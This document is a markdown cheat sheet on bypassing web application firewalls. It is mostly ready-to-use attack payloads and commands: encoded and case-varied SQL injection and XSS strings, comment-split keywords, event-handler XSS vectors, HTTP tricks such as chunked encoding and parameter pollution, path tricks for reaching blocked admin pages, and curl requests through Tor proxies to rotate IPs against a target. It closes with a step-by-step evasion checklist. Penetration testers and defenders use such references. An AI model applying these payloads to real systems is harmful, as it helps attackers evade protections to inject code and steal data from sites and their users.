# 🛡️ WAF Bypass Techniques

## Overview

Web Application Firewalls (WAFs) inspect HTTP traffic for malicious patterns. Bypass techniques exploit blind spots in regex rules, encoding handling, and protocol parsing.

---

## Encoding Bypasses

```
# URL encoding
<script>  →  %3Cscript%3E
'         →  %27
=         →  %3D

# Double URL encoding
<  →  %253C  (decoded twice: %3C → <)

# HTML entities (XSS context)
<script>  →  &#60;script&#62;
alert     →  &#97;&#108;&#101;&#114;&#116;

# Unicode
<  →  \u003C
>  →  \u003E
'  →  \u0027
```

---

## Case Variation

```sql
SELECT  →  SeLeCt
UNION   →  UnIoN
WHERE   →  wHeRe

# Mixed case XSS
<ScRiPt>alert(1)</ScRiPt>
<IMG SRC=x OnErRoR=alert(1)>
```

---

## Comment Injection (SQL)

```sql
UNION/**/SELECT
UN/**/ION/**/SELECT
/*!UNION*//*!SELECT*/
UN/*!00000*/ION SELECT
```

---

## HTTP-Level Bypasses

```
# Chunked Transfer Encoding
Transfer-Encoding: chunked
(WAFs may not reassemble chunks before inspection)

# Parameter pollution
?id=1&id=2 UNION SELECT 1,2,3
?search=<scr&search=ipt>alert(1)</script>

# Different content types
Content-Type: application/x-www-form-urlencoded  →  try  application/json
Content-Type: text/xml  →  may bypass different WAF rules

# Large body (WAF has payload size limit)
# Pad request with thousands of harmless bytes before the payload
```

---

## Path-Based Bypasses

```
/admin.php      → blocked
/admin.php/     → allowed
/admin.PHP      → allowed (case insensitive OS)
/./admin.php    → allowed
//admin.php     → allowed
/admin.php%09   → allowed (tab after extension)
```

---

## SQLi-Specific Bypasses

```sql
# Space alternatives
SELECT/**/username/**/FROM/**/users
SELECT%09username%09FROM%09users    (tab)
SELECT%0aFROM                        (newline)

# Comment styles
-- -
#
/*!50000 */
/*! */

# String splitting
'ad'||'min'            (Oracle/SQLite)
CONCAT('ad','min')     (MySQL)
'ad'+'min'             (MSSQL)

# Keyword splitting (MySQL)
SEL/**/ECT
UN/**/ION
```

---

## XSS-Specific Bypasses

```html
# Blocked: <script>
# Try:
<svg/onload=alert(1)>
<img src=x onerror=alert(1)>
<body onload=alert(1)>
<details open ontoggle=alert(1)>
<input autofocus onfocus=alert(1)>
<video src=x onerror=alert(1)>
<audio src=x onerror=alert(1)>

# Blocked: alert
# Try:
a=alert,a(1)
[1].find(alert)
top["al"+"ert"](1)
(alert)(1)
window['alert'](1)
eval('ale'+'rt(1)')
```

---

## IP Rotation

```bash
# Rotate source IPs using Tor, VPN, or proxy list
# Some WAFs block after N requests from same IP

# Use curl with proxy
curl -x socks5h://127.0.0.1:9050 https://target.com/?id=1'

# With Burp: Settings → Network → SOCKS proxy  
```

---

## Checklist

- [ ] Identify the WAF (error pages, headers, response patterns)
- [ ] Try URL encoding + double encoding of payload chars
- [ ] Try case variation on keywords
- [ ] Try SQL comment injection between keywords
- [ ] Test chunked transfer encoding
- [ ] Test HTTP parameter pollution
- [ ] Try different Content-Type headers
- [ ] Test with Burp Repeater and manually iterate

---

## WAF Identification Tools

```bash
# wafw00f – detect WAF
pip install wafw00f
wafw00f https://target.com

# Identify via headers
curl -I https://target.com | grep -i "X-Sucuri\|X-Firewall\|Cloudflare\|Incap"
```

---

## References

- [PayloadsAllTheThings - WAF Bypass](https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/WAF%20Bypass)
- [HackTricks - WAF Bypass](https://book.hacktricks.xyz/pentesting-web/waf-bypass)
- [wafw00f](https://github.com/EnableSecurity/wafw00f)
